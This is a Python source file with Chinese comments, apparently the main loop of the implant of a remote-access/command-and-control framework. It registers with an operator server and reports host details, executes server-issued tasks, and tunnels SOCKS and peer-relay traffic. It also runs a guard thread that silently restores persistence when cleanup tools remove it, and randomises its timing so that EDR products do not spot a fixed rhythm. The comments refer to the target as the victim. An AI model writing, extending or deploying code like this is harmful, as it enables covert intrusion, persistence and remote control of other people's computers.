# -*- coding: utf-8 -*-
"""植入体主循环 Agent（自 agent.py 拆出，1.0.7）。"""
import base64
import os
import platform
import random
import socket
import sys
import threading
import time

from .. import __version__
from ..common.protocol import (MSG_CONTROL, MSG_ERROR, MSG_EVENT, MSG_PING, MSG_POLL,
                               MSG_PONG, MSG_REGISTER, MSG_REGISTER_ACK, MSG_RELAY,
                               MSG_RESULT, MSG_STREAM, MSG_TASK, derive_psk, envelope)
from . import ops
from .runtime import cfg_int
from .executor import Executor
from .identity import _host_uid, _username
from .transports import DnsTransport, HttpTransport, TcpTransport
from .relay_parent import start_relay_parent
from .rhythm import Rhythm
from .state import load_state
from .hotcfg import handle_control
from .endpoints import EndpointPool
from .residency import bootstrap_residency
from .term import TermManager
from .xfer import XferManager
from ..common.endpoints import endpoint_summary


class Agent:
    def __init__(self, cfg):
        self.psk = derive_psk(base64.b64decode(cfg["server_pub"]),
                              base64.b64decode(cfg["build_token"]))
        loaded = load_state(self.psk, cfg.get("build_id", ""))
        self._state_patch = {k: v for k, v in loaded.items() if not k.startswith("_")}
        cfg = __import__("yitian.implant.hotcfg", fromlist=["restore_cfg"]).restore_cfg(dict(cfg), self._state_patch)
        self.cfg = cfg
        self.executor = Executor(cfg)
        self.executor._agent = self
        self.sleep = cfg_int(cfg, "sleep", 5)
        self.jitter = cfg_int(cfg, "jitter", 20)
        self.rhythm = Rhythm(cfg)
        self._wake = threading.Event(); self._idle = 0
        self._last_task_ts = self._last_rx = time.time()
        self._cfg_seq = 0
        self._last_dd_seq = 0
        self.caps = {"hotcfg", "rhythm", "endpoints", "pty", "xfer", "adaptive", "update"}
        self.endpoint_pool = EndpointPool(__import__("yitian.implant.mesh", fromlist=["augment_endpoints"]).augment_endpoints(cfg)); __import__("yitian.implant.mesh", fromlist=["start_discovery"]).start_discovery(self)
        self.terms = TermManager(self); self.xfers = XferManager(self)
        self.cur_ep = None; self.mode = cfg.get("mode", "session")
        self.running = True
        self.transport = None; self.registered = False; self._pending_reconnect = False; self._force_reconnect = False
        self.kill_date = cfg.get("kill_date", "")
        # 常驻看护只允许起一条，避免重连时叠加出多条看护线程
        self._guard_started = False
        # 已执行过的 task_id。服务端 requeue_stale 会在重连时把
        # 「发出去了但没等到结果」的任务退回队列重发——如果目标机其实
        # 执行了、只是结果丢了（断线、半开连接），命令会跑第二遍。
        # 用集合挡一道：见过就只补发结果、不重复执行。
        # 上限 512 条，FIFO 淘汰，长跑进程不会无限吃内存。
        self._done_ids = set(); self._done_order = []

    # ----------------------------------------------------------- 传输选择 --
    def _make_transport(self, slot=None):
        cfg = self.cfg
        if slot is not None:
            cfg = dict(self.cfg)
            cfg.update(slot.get("cfg") or {})
        t = cfg.get("transport", "tcp")
        # https 必须落到 HttpTransport。原来这里写的是
        #   if t in ("tcp", "https"): return TcpTransport(...)
        # 分支在前，https 永远进不到下面那行，实际跑的是「TLS 包裹裸协议」。
        # 而 C# 侧 MakeTransport 里 https 走的是 HttpTransport，
        # 同一个 --transport https 在两种语言下行为完全不同。
        # 服务端 https_port 默认 0、tls_cert 默认空，Python 轨选 https
        # 会静默连不上，且报错只说「连接失败」，看不出是语义分叉。
        if t == "tcp":
            return TcpTransport(cfg, self.psk)
        if t in ("http", "https"):
            return HttpTransport(cfg, self.psk)
        if t == "dns":
            return DnsTransport(cfg, self.psk)
        return TcpTransport(cfg, self.psk)

    # ------------------------------------------------------------ 注册包 --
    def _register_body(self):
        return {
            "hostname": socket.gethostname(),
            "username": _username(),
            "os": platform.system(),
            "arch": platform.machine(),
            "pid": os.getpid(),
            "sleep": self.sleep,
            "jitter": self.jitter,
            "parent": self.cfg.get("parent", ""),
            # 版本号只维护 yitian/__init__.py 一处；这里原先写死 1.0.0，
            # 发版时漏改，Linux 会话在分控里一直显示旧版本。
            "ver": "%s-py" % __version__,
            # 上报载荷轨。C# 版注册包里带 "cs"，这里补上 "py"。
            # 图形界面靠这个字段决定哪些命令按钮该亮——Python 轨没有
            # 内核层、注入、提权那一套，不分轨的话操作员会一直点到
            # 「未知命令」。
            "lang": "py",
            # 和 C# 轨保持同一份语义：握手 HELLO 里已经带过一次，这里再报
            # 一次是给「HTTP/DNS 握手与 REGISTER 之间服务端重启过」兜底。
            # 那种情况下服务端内存里的会话是新建的、host_uid 为空，
            # 只能靠注册包补齐，否则这条会话重启前后 id 派生规则不一致。
            "host_uid": _host_uid().hex(),
            "caps": sorted(self.caps),
            "rhythm": self.rhythm.snapshot(),
            "next": round(max(1.0, self.rhythm.delay(idle_count=self._idle)), 3),
            "endpoint": endpoint_summary(self.cur_ep["cfg"] if self.cur_ep else None),
            "env": __import__("yitian.implant.envprobe", fromlist=["collect"]).collect(), "relay": __import__("yitian.implant.mesh", fromlist=["relay_info"]).relay_info(self.cfg, len(self.executor.streams)),
            "updated_from": __import__("yitian.implant.hotupdate", fromlist=["updated_from_marker"]).updated_from_marker(),
        }

    # ------------------------------------------------------------- 运行 --
    def run(self):
        if self.kill_date:
            if time.strftime("%Y-%m-%d") > self.kill_date:
                return
        delay = self.rhythm.startup_delay()
        if delay > 0:
            self._wake.wait(delay)
            self._wake.clear()
        self._bootstrap_residency()
        self._start_guard()
        while self.running:
            self._force_reconnect = False
            slot = self.endpoint_pool.select() if self.endpoint_pool.eps else None
            if self.endpoint_pool.eps and slot is None:
                self._wake.wait(self.endpoint_pool.wait_seconds())
                self._wake.clear()
                continue
            self.cur_ep = slot
            connected = False
            try:
                self.transport = self._make_transport(slot)
                self.transport.connect()
                connected = True
                if slot is not None:
                    self.endpoint_pool.success(slot)
                if self.cfg.get("relay_port"):
                    self._start_relay_parent(self.cfg["relay_port"])
                if self.mode == "session" and isinstance(self.transport, TcpTransport):
                    self._session_loop()
                else:
                    self._beacon_loop()
            except Exception as exc:
                if self.cfg.get("debug"):
                    sys.stderr.write("[agent] %s: %s\n" % (type(exc).__name__, exc))
            finally:
                try:
                    if self.transport:
                        self.transport.close()
                except Exception:
                    pass
                try: self.terms.close_all()
                except Exception: pass
            if slot is not None and self.running:
                self.endpoint_pool.failure(slot)
            if connected:
                self._backoff()
            else:
                time.sleep(random.uniform(0.5, 1.5))

    def _backoff(self):
        base = max(1, self.sleep)
        j = random.uniform(0, max(0, min(99, self.jitter)) / 100.0)
        time.sleep(base * (1 + j))

    # --------------------------------------------------------- 首次驻留 --
    def _bootstrap_residency(self):
        return bootstrap_residency(self)

    def _start_guard(self):
        """起一条低频自愈线程：驻留被清就补回去。

        一次性驻留在真实环境里会被持续对抗，清理工具删启动项、
        杀软隔离驻留副本、用户手动取消计划任务。没有看护就等于
        「掉一次线就永久失联，除非受害者再点一次样本」。

        周期取 120~200 秒随机：固定周期本身是行为特征（EDR 会看
        「每 N 秒一次注册表写入」这种节律）。每轮只做读操作，
        只有发现缺失才写，正常机器上开销可忽略。

        只在构建期开了 autopersist / autohide 时才起，且全程静默
        看护失败不能影响主循环。
        """
        if not (self.cfg.get("autopersist") or self.cfg.get("autohide")):
            return
        if getattr(self, "_guard_started", False):
            return
        self._guard_started = True

        def loop():
            while self.running:
                time.sleep(random.uniform(120, 200))
                if not self.running:
                    return
                try:
                    notes = ops.repair_missing()
                    if notes and self.cfg.get("debug"):
                        sys.stderr.write("[agent] guard: %s\n" % "; ".join(notes))
                except Exception as exc:
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] guard: %r\n" % (exc,))

        threading.Thread(target=loop, daemon=True).start()

    # ------------------------------------------------------ session 模式 --
    def _session_loop(self):
        """长连接模式：注册 -> 心跳 -> 读线程分发任务。

        返回即表示这条连接已断，由 run() 退避后重连。

        注意这里不能把 self.running 置 False。早期实现如此，后果是：
        读线程一死（WiFi 切换、休眠唤醒、服务端重启、中间设备掐连接），
        running 变 False，run() 的 while 循环立刻退出、进程结束
        一次网络抖动就永久失联，只能等受害者重新点样本。C# 侧
        （Agent.Run）只在该字段被显式关闭时才退出，断线一律重连，
        两边行为必须一致。
        """
        tr = self.transport
        tr.send_frame(envelope(MSG_REGISTER, self._register_body())); self.xfers.on_connected()
        # 启动读线程
        def on_env(env): self._last_rx = time.time(); self._handle_env(env, push=True)
        th = threading.Thread(target=tr.read_loop, args=(on_env,), daemon=True); th.start()
        __import__("yitian.implant.watchdog", fromlist=["start_rx_watchdog"]).start_rx_watchdog(self, tr, th)
        # 心跳
        while self.running and th.is_alive():
            if time.time() - self._last_task_ts >= self.sleep:
                self._idle += 1
            else:
                self._idle = 0
            delay = self.rhythm.next_delay(self._idle)
            self._wake.wait(delay)
            self._wake.clear()
            try:
                tr.send_frame(envelope(MSG_PING, {"ts": int(time.time()), "next": delay}))
                if time.time() - self._last_rx > max(20, int(self.rhythm.max_delay_bound() * 2 + 15)):
                    break
            except Exception:
                break

    # ------------------------------------------------------- beacon 模式 --
    def _beacon_loop(self):
        """纯拉模式：注册 -> 轮询 -> 执行 -> 回传。

        注意：HTTP/DNS 传输没有 send_frame，所有上行都必须走 roundtrip。
        早期版本在这里误用 send_frame，导致 AttributeError 被外层捕获后
        反复重连（表现为「上线但收不到任务」）。
        """
        tr = self.transport
        envs = tr.roundtrip(envelope(MSG_REGISTER, self._register_body()))
        for e in envs:
            self._handle_env(e, push=False)
        while self.running and not self._force_reconnect:
            delay = self.rhythm.next_delay(self._idle)
            self._wake.wait(delay)
            self._wake.clear()
            if not self.running:
                break
            envs = tr.roundtrip(envelope(MSG_POLL, {
                "ts": int(time.time()), "next": self.rhythm.next_delay(self._idle)}))
            got_task = any(isinstance(e, dict) and e.get("t") == MSG_TASK for e in (envs or []))
            self._idle = 0 if got_task else self._idle + 1
            for e in (envs or []):
                self._handle_env(e, push=True)

    # ------------------------------------------------------- P2P 父节点 --
    def _start_relay_parent(self, listen_port):
        return start_relay_parent(self, listen_port)

    def _jittered_sleep(self):
        base = max(1, self.sleep)
        j = random.uniform(0, max(0, min(99, self.jitter)) / 100.0)
        return base * (1 + j)

    # --------------------------------------------------------- 信封处理 --
    def _handle_env(self, env, push=True):
        """分发单条信封。

        整个函数必须自己兜住异常，不能让它冒到调用方：
          * session 模式的 read_loop 已经有一层 try/except 包着 on_env；
          * 但 beacon 模式（_beacon_loop）是直接 for e in envs: self._handle_env(e)，
            没有保护。一旦某条信封里的字段畸形（服务端版本不一致、
            sleep 被写成 "abc"、args 里 port 是字符串），int() 抛 ValueError
            就会把整轮轮询炸掉，这一批 envs 里排在后面的任务全部丢失。
            而服务端已经把状态标成「已下发」，永远不会重发。
        所以这里逐条兜住，坏一条只丢一条。
        """
        try:
            self._dispatch_env(env)
        except Exception as exc:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] dispatch %r: %r\n" % (
                    env.get("t") if isinstance(env, dict) else env, exc))

    def _dispatch_env(self, env):
        t = env.get("t")
        if t == MSG_TASK:
            for task in env["b"].get("tasks", []):
                # 单个任务出错不能影响同批次的其它任务
                try:
                    self._exec_task(task)
                except Exception as exc:
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] task %r: %r\n" % (
                            task.get("id"), exc))
        elif t == MSG_STREAM:
            self._handle_stream(env["b"])
        elif t == MSG_PONG:
            pass
        elif t == MSG_REGISTER_ACK:
            self.registered = True
            for k in ("sleep", "jitter"):
                if k in env["b"]:
                    try:
                        v = int(env["b"][k])
                        if k == "sleep" and v > 0:
                            self.sleep = v
                        if k == "jitter" and 0 <= v <= 90:
                            self.jitter = v
                    except (TypeError, ValueError):
                        pass
            self.rhythm.update(sleep=self.sleep, jitter=self.jitter)
            if isinstance(env["b"].get("rhythm"), dict):
                self.cfg["rhythm"] = env["b"]["rhythm"]
                self.rhythm = Rhythm(dict(self.cfg, sleep=self.sleep, jitter=self.jitter),
                                     rng=self.rhythm._rng, clock=self.rhythm._clock)
        elif t == MSG_ERROR:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] server: %s\n" % env["b"].get("msg"))
        elif t == MSG_RELAY:
            self._handle_relay(env["b"])
        elif t == MSG_CONTROL:
            self._handle_control(env["b"])

    def _handle_control(self, body):
        try:
            handle_control(self, body)
        except Exception as exc:
            if self.cfg.get("debug"):
                sys.stderr.write("[agent] control: %r\n" % exc)

    # ------------------------------------------------------- P2P 子节点 --
    def _handle_relay(self, body):
        """父节点角色收到服务端下发的 RELAY(data)：写进对应子连接。"""
        rid = body.get("rid")
        act = body.get("action")
        c = self.executor.streams.get(rid)
        if act == "data" and c:
            try:
                c.sendall(body.get("data") or b"")
            except Exception:
                pass
        elif act == "close" and c:
            try:
                c.close()
            except Exception:
                pass
            self.executor.streams.pop(rid, None)

    def _exec_task(self, task):
        self._idle = 0
        self._last_task_ts = time.time()
        tid = task.get("id")
        cmd = task.get("cmd")
        args = task.get("args") or {}

        # 幂等：同一个 task_id 只执行一次。
        #
        # 服务端那层锁（core._take_tasks 里的 with sess.lock）只能保证
        # 「同一批不会被两个并发 poll 各取一次」，管不了这种情况：
        # 任务已经写进连接、目标机也执行了，但结果帧在回来的路上丢了
        # （断线 / 半开连接 / 主循环卡住）。服务端 requeue_stale 会把它
        # 退回队列重发，目标机收到同一个 id 再跑一遍。
        # 对 rm、format、persist 这类命令，跑两遍不是「重复」而是事故。
        #
        # 重复投递时回一条 status=0 的空结果，让服务端把任务置成完成，
        # 不至于永远停在「已发送」。
        if tid is not None:
            if tid in self._done_ids:
                try:
                    if isinstance(self.transport, TcpTransport):
                        self.transport.send_frame(envelope(MSG_RESULT, {
                            "task_id": tid, "data": b"", "eof": True,
                            "status": 0}))
                except Exception:
                    pass
                return
            self._done_ids.add(tid)
            self._done_order.append(tid)
            if len(self._done_order) > 512:
                old = self._done_order.pop(0)
                self._done_ids.discard(old)

        def emit(data, eof=False, status=0):
            payload = {"task_id": tid, "data": data, "eof": eof, "status": status}
            try:
                if isinstance(self.transport, TcpTransport):
                    self.transport.send_frame(envelope(MSG_RESULT, payload))
                else:
                    # beacon 模式：结果随下次轮询带回
                    self.transport.roundtrip(envelope(MSG_RESULT, payload))
            except Exception:
                pass

        if cmd == "socks_open":
            self._open_socks(tid, args, emit)
            return
        threading.Thread(target=self.executor.run, args=(cmd, args, emit),
                         daemon=True).start()

    # --------------------------------------------------------- SOCKS 流 --
    def _open_socks(self, tid, args, emit):
        # port 来自服务端下发的任务参数，可能是字符串 / None / 缺失。
        # 裸 int() 抛 ValueError 会把整批任务一起带走，且服务端在收到 status
        # 之前不会给 SOCKS 客户端回 REP，客户端只能干等到超时。
        sid = args.get("stream")
        host = args.get("host")
        try:
            port = int(args.get("port", 0))
            if not (0 < port < 65536):
                raise ValueError("端口越界: %r" % (port,))
            if not host:
                raise ValueError("缺少 host")
        except (TypeError, ValueError) as exc:
            self._send_stream_status(sid, False)
            emit(("socks 参数非法: %s" % exc).encode(), eof=True, status=3)
            return
        try:
            s = socket.create_connection((host, port), timeout=15)
        except Exception as exc:
            # 必须回报 fail：服务端在拿到状态之前不会给 SOCKS 客户端回 REP，
            # 不报就会一直等到 20 秒超时，客户端看到的是「连接超时」而不是
            # 「连接被拒绝」，排查时会误判成链路问题。
            self._send_stream_status(sid, False)
            emit(("socks 连接失败: %s" % exc).encode(), eof=True, status=3)
            return
        self.executor.streams[sid] = s
        self._send_stream_status(sid, True)

        def pump():
            while True:
                try:
                    data = s.recv(16384)
                except Exception:
                    break
                if not data:
                    break
                self._send_stream(sid, data)
            self._send_stream(sid, b"", close=True)
            try:
                s.close()
            except Exception:
                pass
            self.executor.streams.pop(sid, None)

        threading.Thread(target=pump, daemon=True).start()
        emit(b"", eof=False)

    def _send_stream_status(self, sid, ok, err=""):
        """回报流的建立结果。服务端靠它决定 SOCKS5 的 REP 码。"""
        body = {"stream": sid, "status": "ok" if ok else "fail"}
        if err: body["err"] = str(err)[:500]
        try:
            if isinstance(self.transport, TcpTransport):
                self.transport.send_frame(envelope(MSG_STREAM, body))
            else:
                self.transport.roundtrip(envelope(MSG_STREAM, body))
        except Exception:
            pass

    def _handle_stream(self, body):
        sid = body.get("stream")
        if body.get("action") == "open" and body.get("kind") in ("term", "xfer"):
            (self.xfers if body.get("kind") == "xfer" else self.terms).open(sid, body); return
        if body.get("action") == "open" and body.get("kind") == "socks":
            # 服务端要求开流。这里的 emit 不能是空 lambda，失败要能回传。
            # 否则服务端只能干等超时。
            def _emit(data, eof=False, status=2):
                if eof and status == 3:
                    try:
                        self._send_stream_status(sid, False)
                    except Exception:
                        pass
            self._open_socks(0, body, _emit)
            return
        if self.terms.handle(sid, body) or self.xfers.handle(sid, body): return
        s = self.executor.streams.get(sid)
        if not s:
            return
        data = body.get("data", b"")
        if data:
            try:
                s.sendall(data)
            except Exception:
                pass
        if body.get("close"):
            try:
                s.close()
            except Exception:
                pass
            self.executor.streams.pop(sid, None)

    def _send_stream(self, sid, data, close=False):
        try:
            if isinstance(self.transport, TcpTransport):
                self.transport.send_frame(envelope(MSG_STREAM, {
                    "stream": sid, "data": data, "close": close}))
            else:
                self.transport.roundtrip(envelope(MSG_STREAM, {
                    "stream": sid, "data": data, "close": close}))
        except Exception:
            pass
